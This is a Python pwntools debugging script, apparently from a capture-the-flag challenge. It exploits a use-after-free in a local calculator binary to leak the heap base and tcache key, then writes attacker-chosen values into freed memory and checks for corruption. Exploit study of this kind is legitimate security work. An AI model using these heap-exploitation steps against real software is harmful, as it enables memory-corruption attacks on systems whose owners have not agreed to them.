#!/usr/bin/env python3
"""
Debug the corruption with GDB to understand what's happening
"""
from pwn import *

context.log_level = 'info'
context.arch = 'amd64'

def conn():
    return process('./calc/chall')

def send_expr(p, expr):
    p.recvuntil(b'Enter expression (or quit): ')
    p.sendline(expr.encode() if isinstance(expr, str) else expr)
    line = p.recvline()
    if b'Result = ' in line:
        result = line.split(b'Result = ')[1].strip()
        try:
            return int(result.decode())
        except:
            return result.decode()
    return None

def to_unsigned_128(val):
    if val < 0:
        return val + (1 << 128)
    return val

def main():
    # Start with GDB attached for debugging
    # p = gdb.debug('./calc/chall', '''
    # break *0x402d8e
    # continue
    # ''')

    p = conn()

    log.info("=== Debug Corruption ===")

    # Step by step with pauses for manual inspection
    log.info("\n[1] Adding '3'")
    send_expr(p, "3")
    log.info("    Sent '3', memo['3']=0, memo_vec[0]=Int128(0)")

    log.info("\n[2] Sending '1+2+3' to trigger UAF and heap leak")
    r = send_expr(p, "1+2+3")

    leaked = to_unsigned_128(r - 3)
    low_64 = leaked & ((1 << 64) - 1)
    high_64 = (leaked >> 64) & ((1 << 64) - 1)
    heap_base = low_64 << 12

    log.success(f"    Heap base: {hex(heap_base)}")
    log.info(f"    Tcache key: {hex(high_64)}")

    # Verify the heap base by checking tcache key
    # key = tcache_perthread_struct ^ chunk_addr
    # tcache_perthread is at heap_base + 0x10
    # So: chunk_addr = key ^ (heap_base + 0x10)
    tcache_struct = heap_base + 0x10
    chunk_from_key = high_64 ^ tcache_struct
    log.info(f"    Chunk addr (from key): {hex(chunk_from_key)}")
    log.info(f"    Chunk>>12: {hex(chunk_from_key >> 12)}")
    log.info(f"    Leaked low: {hex(low_64)}")

    if (chunk_from_key >> 12) == low_64:
        log.success("    Chunk address verified!")

    log.info("\n[3] Adding '77'")
    send_expr(p, "77")

    log.info("\n[4] Triggering UAF write with 0xDEADBEEFCAFEBABE")
    write_val = 0xDEADBEEFCAFEBABE
    r = send_expr(p, f"{write_val}+77")
    log.info(f"    Result: {r}")

    log.info("\n[5] Adding 5 new keys to trigger chunk reuse")
    for i in range(5):
        log.info(f"    Adding {10000+i}")
        send_expr(p, str(10000 + i))

    log.info("\n[6] Checking key '3' for corruption")
    r = send_expr(p, "0+3")

    if r != 3:
        log.success(f"    CORRUPTED! Result: {r}")
        unsigned = to_unsigned_128(r)
        low = unsigned & ((1 << 64) - 1)
        high = (unsigned >> 64) & ((1 << 64) - 1)
        log.info(f"    Low:  {hex(low)}")
        log.info(f"    High: {hex(high)}")

        # Analyze the corruption
        if low == (heap_base >> 12):
            log.info("    Low is heap_base>>12 (tcache mangled next for NULL)")
            log.info("    This means we're reading from a freed tcache chunk!")
        else:
            log.info(f"    Low is NOT heap_base>>12 ({hex(heap_base>>12)})")

    else:
        log.warning(f"    No corruption, result is correct: {r}")

    log.info("\n[7] Trying more allocations")
    for i in range(10):
        send_expr(p, str(20000 + i))

    log.info("\n[8] Re-checking key '3'")
    r = send_expr(p, "0+3")
    log.info(f"    Result: {r}")

    p.interactive()

if __name__ == '__main__':
    main()
